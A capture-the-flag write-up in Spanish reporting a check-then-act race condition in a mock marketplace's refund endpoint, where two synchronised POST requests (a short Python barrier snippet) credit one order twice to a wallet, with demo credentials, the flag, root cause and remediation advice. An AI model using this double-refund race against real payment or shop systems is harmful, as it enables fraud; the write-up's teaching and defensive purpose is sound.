# Marea Mercado

**Flag:** VDP{m4r34_4b0n0_d0bl3}

**Resumen**

El reembolso de un pedido entregado en Marea Mercado es una operación de «comprobar y luego actuar» no atómica: `POST /pedidos/{pedido}/reembolso` valida el estado (`Entregado` / sin reembolsos), confirma el reverso con la pasarela Marea Pay («en unos segundos») y después marca el pedido como `Reembolsado` y abona el total al monedero. Enviando **dos peticiones simultáneas** del mismo reembolso sobre `MM-26-1045` (Entregado, $38.200), ambas superan la comprobación antes de que la primera termine y la pasarela registra dos reversos para el mismo pedido: la API responde `302` a las dos y la pasarela deja el pedido en conciliación con la referencia `VDP{m4r34_4b0n0_d0bl3}`. El monedero pasó de $5.600 a $82.000 (dos abonos de $38.200 con referencias `MP-790001` y `MP-790002`) rompiendo la regla «un pedido entregado se reembolsa una sola vez».

**Pasos para reproducir**

Base: `https://0a529227f97f.vpd.do`.

1. Iniciar sesión con la cuenta de trabajo `maria.mosquera@correo.test` / `MareaDemo2026` (`POST /ingreso` con `csrf_token`). En `GET /panel` aparecen los pedidos `MM-26-1045` (`Entregado`, $38.200), `MM-26-1042` (`Entregado`, $32.300), `MM-26-1048` (`Pagado`, $30.200) y `MM-26-1039` (`Reembolsado`, $5.600); el monedero tiene **$5.600**.

2. Abrir `GET /pedidos/MM-26-1045`: estado `Entregado`, sección «Reembolsos del pedido: Sin reembolsos registrados en este pedido» y el formulario:

   ```html
   <form method="post" action="/pedidos/MM-26-1045/reembolso">
     <input type="hidden" name="csrf_token" value="RaRHhE3xeuFHwz4TMfNsPEXz9qGlt-od0u223StdmT0" />
     <button class="boton coral" type="submit">Pedir reembolso al monedero</button>
   </form>
   ```

   La página avisa: «Puedes pedir el reembolso del total y el dinero se abona a tu monedero Marea Pay. El reverso lo confirma la pasarela en unos segundos.»

3. Lanzar dos `POST /pedidos/MM-26-1045/reembolso` **en paralelo**, cada uno en su propia conexión HTTPS, con la misma sesión (`session` del navegador) y el mismo `csrf_token`, sincronizados con una barrera para que salgan a la vez (el script de la prueba precalentó las dos conexiones con un GET al pedido y liberó ambas con `threading.Barrier(2)`):

   ```python
   barrier = threading.Barrier(2)
   def worker(i):
       # conexión y cookie de la sesión de María; GET previo a /pedidos/MM-26-1045
       barrier.wait()                       # las dos salen a la vez
       conn.request("POST", "/pedidos/MM-26-1045/reembolso",
                    body=urlencode({"csrf_token": CSRF}).encode(),
                    headers={"Cookie": cookie, "Content-Type":
                             "application/x-www-form-urlencoded",
                             "Referer": BASE + "/pedidos/MM-26-1045"})
   ```

   Resultado de las dos peticiones:

   ```
   (1, 302, '/pedidos/MM-26-1045', 0.344 s)
   (2, 302, '/pedidos/MM-26-1045', 0.346 s)
   ```

   (Un POST sin la cookie de sesión devuelve `400` «No pudimos validar el formulario» y no cambia nada; con la sesión, ambas peticiones simultáneas son aceptadas.)

4. Leer `GET /pedidos/MM-26-1045` después de la carrera: el pedido queda en **`Reembolsado`**, pero con **dos** reembolsos registrados:

   ```
   Reembolsos del pedido
   Referencia   Concepto                               Monto
   MP-790001    Reverso Marea Pay · reembolso de pedido  $ 38.200
   MP-790002    Reverso Marea Pay · reembolso de pedido  $ 38.200

   Pedido en conciliación con Marea Pay
   La pasarela registró 2 reversos sobre este mismo pedido y lo dejó en revisión.
   Conserva esta referencia para consultar el estado de la conciliación con el mercado.
   Referencia de conciliación: VDP{m4r34_4b0n0_d0bl3}
   ```

5. Leer `GET /monedero`: saldo **$82.000** (antes $5.600) y movimientos:

   ```
   2026-12-20 18:45  Reembolso  MP-790002  MM-26-1045  + $ 38.200
   2026-12-20 18:45  Reembolso  MP-790001  MM-26-1045  + $ 38.200
   2026-11-19 09:42  Reembolso  MP-771204  MM-26-1039  + $ 5.600   (sembrado)
   ```

   El segundo pedido entregado (`MM-26-1042`) y el pagado (`MM-26-1048`) no se tocaron; el botón de reembolso de `MM-26-1045` desaparece al quedar en `Reembolsado`, pero los dos reversos ya fueron registrados y acreditados.

6. Controles: con una sola petición previa (sin la carrera) el pedido sigue `Entregado` y sin reembolsos; el `POST` exige sesión y CSRF válidos (`400` si faltan). La prueba no abre más de dos reintentos simultáneos ni toca pedidos ajenos; el estado inicial era monedero $5.600 y `MM-26-1045` sin reembolsos.

**Causa raíz**

La comprobación y la acción del reembolso no son atómicas (condición de carrera clásica check-then-act / TOCTOU). `POST /pedidos/{pedido}/reembolso` comprueba que el pedido esté `Entregado` (o sin reembolsos) y luego llama a la pasarela, que tarda «unos segundos» en confirmar el reverso; solo después actualiza el pedido a `Reembolsado` y acredita el monedero. Dos solicitudes simultáneas llegan a la comprobación antes de que la primera confirme y escriba el estado; ninguna está bloqueada sobre el pedido y no hay una clave de idempotencia ni una restricción única por pedido que impida crear dos reversos. Ambas pasan la validación, ambas obtienen confirmación de la pasarela y ambas acreditan el total (`MP-790001` y `MP-790002`), dejando el pedido en conciliación por doble reverso.

**Impacto**

Una compradora puede conseguir que el mercado le acredite dos veces el total de un mismo pedido entregado en su monedero Marea Pay, sin que exista un segundo motivo de reembolso: en la prueba, `MM-26-1045` ($38.200) generó dos abonos de $38.200 y el saldo pasó de $5.600 a $82.000. Es una pérdida directa para Marea Mercado y para la conciliación con Marea Pay, que queda con un pedido con dos reversos en revisión; además se puede repetir con otros pedidos entregados si el atacante envía de nuevo las dos solicitudes, y erosiona la confianza en la regla de negocio y en el monedero. El alcance es la cuenta de la compradora sobre sus propios pedidos; no se tocaron cuentas ajenas.

**Remediación sugerida**

1. Hacer el paso de estado atómico y reservar el reembolso antes de llamar a la pasarela: por ejemplo, en una transacción `UPDATE pedidos SET estado='reembolsando' (o reembolsado) WHERE codigo=? AND estado='entregado'` comprobando que la fila afectada sea exactamente 1, o `SELECT ... FOR UPDATE` + cambio de estado dentro de la misma transacción; solo la petición que gane la transición puede pedir el reverso a Marea Pay. La segunda petición debe recibir `409` (reembolso en curso/ya reembolsado) o devolver el reembolso existente, sin crear otro reverso.
2. Añadir una restricción única en base de datos por `pedido_id` (un solo reembolso/reverso por pedido) y/o una columna de idempotencia: el cliente envía una `Idempotency-Key` para el reembolso y el servidor devuelve el mismo resultado si se repite; la confirmación de la pasarela debe ser también idempotente por referencia de reverso, y el abono al monedero solo se hace una vez por reverso aprobado (clave única en el movimiento del monedero).
3. Si la pasarela confirma de forma asíncrona, guardar el estado `reembolsando` (o una reserva con el id de la solicitud) de forma persistente antes de esperar, para que cualquier otra petición concurrente vea el reembolso en curso; procesar los callbacks con deduplicación por `referencia` y no volver a acreditar al monedero.
4. Pruebas de regresión: (a) dos `POST` concurrentes al reembolso de un pedido `Entregado` → exactamente un reembolso/una referencia y un solo abono en el monedero, la otra petición responde `409`/duplicado; (b) un segundo intento secuencial tras `Reembolsado` → `409` y sin abono; (c) dos callbacks concurrentes con la misma referencia de pasarela → un único abono; (d) la conciliación nunca muestra dos reversos para un pedido; (e) prueba de concurrencia automatizada con barrera/threads y base de datos con restricción única.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 3, «Marea Mercado»; portal `GET /panel`, `GET /pedidos/MM-26-1045`, `POST /pedidos/MM-26-1045/reembolso`; `GET /monedero`; `/ayuda` («¿Cuántos reembolsos puedo pedir por un pedido? Uno… cuando el reverso queda aprobado, el pedido pasa a Reembolsado y el botón desaparece»).
- Evidencia: `MM-26-1045` `Entregado` $38.200 y monedero $5.600 antes; dos POST simultáneos (302 en ~0.34 s) con `threading.Barrier(2)`; detalle con `MP-790001` y `MP-790002` de $38.200, «Pedido en conciliación con Marea Pay / La pasarela registró 2 reversos» y `Referencia de conciliación: VDP{m4r34_4b0n0_d0bl3}`; monedero $82.000.
- OWASP Top 10 2021 A04:2021 – Insecure Design: https://owasp.org/Top10/A04_2021-Insecure_Design/ · CWE-362: Race Condition: https://cwe.mitre.org/data/definitions/362.html · CWE-367: Time-of-check Time-of-use (TOCTOU) Race Condition: https://cwe.mitre.org/data/definitions/367.html
